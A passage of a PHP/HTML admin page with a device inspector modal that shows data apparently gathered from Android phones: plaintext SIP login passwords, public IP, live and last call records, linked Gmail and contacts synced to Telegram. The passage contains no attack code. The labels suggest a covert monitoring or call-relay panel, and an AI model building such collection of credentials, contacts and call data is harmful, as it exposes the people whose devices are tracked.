        'Live Balance: ' + (dev.sip_balance || '—'),
        'Balance API URL: ' + balApiUrl,
        'Recharge URL: ' + (RECHARGE_URL_TEMPLATE.replace('{domain}', sipServer)),
        '',
        'Call Activity:',
        '-------------',
        'Active Call: ' + (dev.active_call ? (dev.active_call_channel + ' ' + dev.active_call_number) : 'None'),
        'Last Call: ' + (dev.last_call_number ? (dev.last_call_direction + ' ' + dev.last_call_number + ' • ' + dev.last_call_duration + ' • ' + dev.last_call_time) : 'None'),
        'Contacts: ' + (dev.contacts_count || 0) + ' items',
        'Gmail: ' + (dev.gmail || 'Not linked')
    ].join('\n');

    copyValueWithToast(report, 'Full Device & SIP Report', btn);
}

document.addEventListener('keydown', function (e) {
    if (e.key === 'Escape') {
        closeDeviceInspector();
    }
});
</script>

<!-- Device & SIP Account Details Inspector Modal -->
<div id="deviceInspectorModal" class="modal-backdrop" onclick="if(event.target===this)closeDeviceInspector();">
    <div class="inspector-modal" role="dialog" aria-modal="true" aria-labelledby="insDeviceTitle">
        <div class="card-head" style="margin-bottom:0; padding-bottom:12px; border-bottom:1px solid var(--border);">
            <div class="card-title-wrap">
                <span class="icon-badge icon-badge-lg" style="--c: var(--blue);">
                    <?= icon_svg('devices', 24) ?>
                </span>
                <div>
                    <h2 id="insDeviceTitle" style="font-size:18px; margin:0;">Device Details</h2>
                    <small id="insDeviceSub" style="color:var(--muted); font-weight:600;">Hardware &amp; Telemetry</small>
                </div>
            </div>
            <div style="display:flex; align-items:center; gap:8px;">
                <span id="insDeviceStatusPill" class="pill pill-green"><span class="dot dot-green"></span> Online</span>
                <button type="button" class="btn btn-soft btn-sm" onclick="closeDeviceInspector()" title="Close (Esc)" style="border-radius:50%; width:34px; height:34px; padding:0; display:flex; align-items:center; justify-content:center;">✕</button>
            </div>
        </div>

        <div class="inspector-body">
            <!-- SIP Account & Profiles -->
            <div>
                <div class="ins-section-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--cyan); width:24px; height:24px;"><?= icon_svg('globe', 14) ?></span>
                    <span>SIP Account &amp; Server Details (Click Any to Copy)</span>
                </div>
                <div class="ins-grid">
                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">SIP Display Name</div>
                            <div id="insSipDisplayName" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insSipDisplayName').textContent, 'Display Name', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Active SIP Handle / User</div>
                            <div id="insSipUser" class="ins-cell-val mono">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insSipUser').textContent, 'SIP User', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">SIP Login Password</div>
                            <div id="insSipPass" class="ins-cell-val mono" style="color:var(--crimson); font-weight:800;">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insSipPass').textContent, 'SIP Password', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">SIP Server / Domain</div>
                            <div id="insSipServer" class="ins-cell-val mono">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insSipServer').textContent, 'SIP Server', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Port &amp; Transport</div>
                            <div id="insSipPortTransport" class="ins-cell-val mono">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insSipPortTransport').textContent, 'Port & Transport', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Live SIP Balance</div>
                            <div id="insSipBalance" class="ins-cell-val" style="color:var(--emerald); font-weight:800;">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insSipBalance').textContent, 'Balance', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Full SIP URI Address</div>
                            <div id="insSipUri" class="ins-cell-val mono" style="color:var(--blue);">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insSipUri').textContent, 'Full SIP URI', this)"><?= icon_svg('copy', 13) ?> Copy Full URI</button>
                    </div>

                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Live Balance API URL (Browser Direct)</div>
                            <div id="insBalApiUrl" class="ins-cell-val mono" style="font-size:12px;">—</div>
                        </div>
                        <div style="display:flex; gap:6px;">
                            <a id="insBalApiLink" href="#" target="_blank" rel="noopener" class="copy-btn-icon" style="text-decoration:none;"><?= icon_svg('link', 13) ?> Test</a>
                            <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insBalApiUrl').textContent, 'Balance API URL', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                        </div>
                    </div>

                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">SIP Balance Recharge Portal</div>
                            <div id="insRechargeUrl" class="ins-cell-val mono" style="font-size:12px;">—</div>
                        </div>
                        <div style="display:flex; gap:6px;">
                            <a id="insRechargeLink" href="#" target="_blank" rel="noopener" class="copy-btn-icon" style="text-decoration:none;"><?= icon_svg('link', 13) ?> Open</a>
                            <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insRechargeUrl').textContent, 'Recharge URL', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                        </div>
                    </div>
                </div>
            </div>

            <!-- Multi-SIP Accounts (if multiple accounts saved in app) -->
            <div id="insMultiSipSection" style="display:none;">
                <div class="ins-section-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--indigo); width:24px; height:24px;"><?= icon_svg('user', 14) ?></span>
                    <span>All Configured SIP Accounts</span>
                </div>
                <div id="insMultiSipList"></div>
            </div>

            <!-- Device Telemetry & Network -->
            <div>
                <div class="ins-section-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald); width:24px; height:24px;"><?= icon_svg('wifi', 14) ?></span>
                    <span>Hardware, Network &amp; System Info</span>
                </div>
                <div class="ins-grid">
                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Device ID (Unique Identifier)</div>
                            <div id="insDeviceId" class="ins-cell-val mono">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insDeviceId').textContent, 'Device ID', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Model &amp; Manufacturer</div>
                            <div id="insDeviceHardware" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insDeviceHardware').textContent, 'Device Hardware', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Android OS &amp; App Version</div>
                            <div id="insOsAppVer" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insOsAppVer').textContent, 'Versions', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Network Telemetry (WiFi Speed / SIM 4G/5G)</div>
                            <div id="insNetworkInfo" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insNetworkInfo').textContent, 'Network Info', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Public IP Address</div>
                            <div id="insIpAddress" class="ins-cell-val mono">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insIpAddress').textContent, 'IP Address', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Last Active / Seen (BD Time)</div>
                            <div id="insLastSeen" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insLastSeen').textContent, 'Last Seen BD', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Online Started (BD Time)</div>
                            <div id="insSessionStart" class="ins-cell-val">—</div>
                        </div>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Active Usage Duration</div>
                            <div id="insActiveUsage" class="ins-cell-val" style="color:var(--emerald); font-weight:800;">—</div>
                        </div>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Last Offline Time (BD)</div>
                            <div id="insLastOffline" class="ins-cell-val">—</div>
                        </div>
                    </div>

                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Country Timezone (Auto) &amp; Device Local Time</div>
                            <div id="insDeviceTimezone" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insDeviceTimezone').textContent, 'Timezone', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">First Registered (BD)</div>
                            <div id="insRegistered" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insRegistered').textContent, 'Registered At', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Contacts Synced to Telegram</div>
                            <div id="insContactsCount" class="ins-cell-val">—</div>
                        </div>
                    </div>
                </div>
            </div>

            <!-- Call Activity -->
            <div>
                <div class="ins-section-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--crimson); width:24px; height:24px;"><?= icon_svg('phone', 14) ?></span>
                    <span>Call Activity &amp; Logs</span>
                </div>
                <div class="ins-grid">
                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Live Call State</div>
                            <div id="insActiveCall" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insActiveCall').textContent, 'Live Call State', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Last Call Record</div>
                            <div id="insLastCall" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insLastCall').textContent, 'Last Call', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>

                    <div class="ins-cell ins-cell-full">
                        <div class="ins-cell-left">
                            <div class="ins-cell-lbl">Linked Gmail Account</div>
                            <div id="insGmail" class="ins-cell-val">—</div>
                        </div>
                        <button type="button" class="copy-btn-icon" onclick="copyValueWithToast(document.getElementById('insGmail').textContent, 'Gmail', this)"><?= icon_svg('copy', 13) ?> Copy</button>
                    </div>
                </div>
            </div>
        </div>

        <div style="display:flex; flex-wrap:wrap; justify-content:space-between; align-items:center; gap:10px; padding-top:12px; border-top:1px solid var(--border); margin-top:4px;">
            <div style="display:flex; gap:8px; flex-wrap:wrap;">
                <button type="button" class="btn btn-primary btn-sm" onclick="copyAllDeviceDetails(this)">
                    <?= icon_svg('copy', 14) ?> Copy All Details (Full Report)
                </button>
                <button type="button" class="btn btn-soft btn-sm" onclick="copyValueWithToast(document.getElementById('insSipUri').textContent, 'SIP URI', this)">
                    <?= icon_svg('copy', 14) ?> Copy SIP URI
                </button>
            </div>
            <button type="button" class="btn btn-soft btn-sm" onclick="closeDeviceInspector()">Close</button>
        </div>
    </div>
</div>

<!-- Floating Copy Feedback Toast -->
<div id="copyToast" class="copy-toast" role="status" aria-live="polite">
    <?= icon_svg('check', 16) ?> <span id="copyToastMsg">Copied to clipboard!</span>
</div>

<?php endif; ?>
</body>
</html>
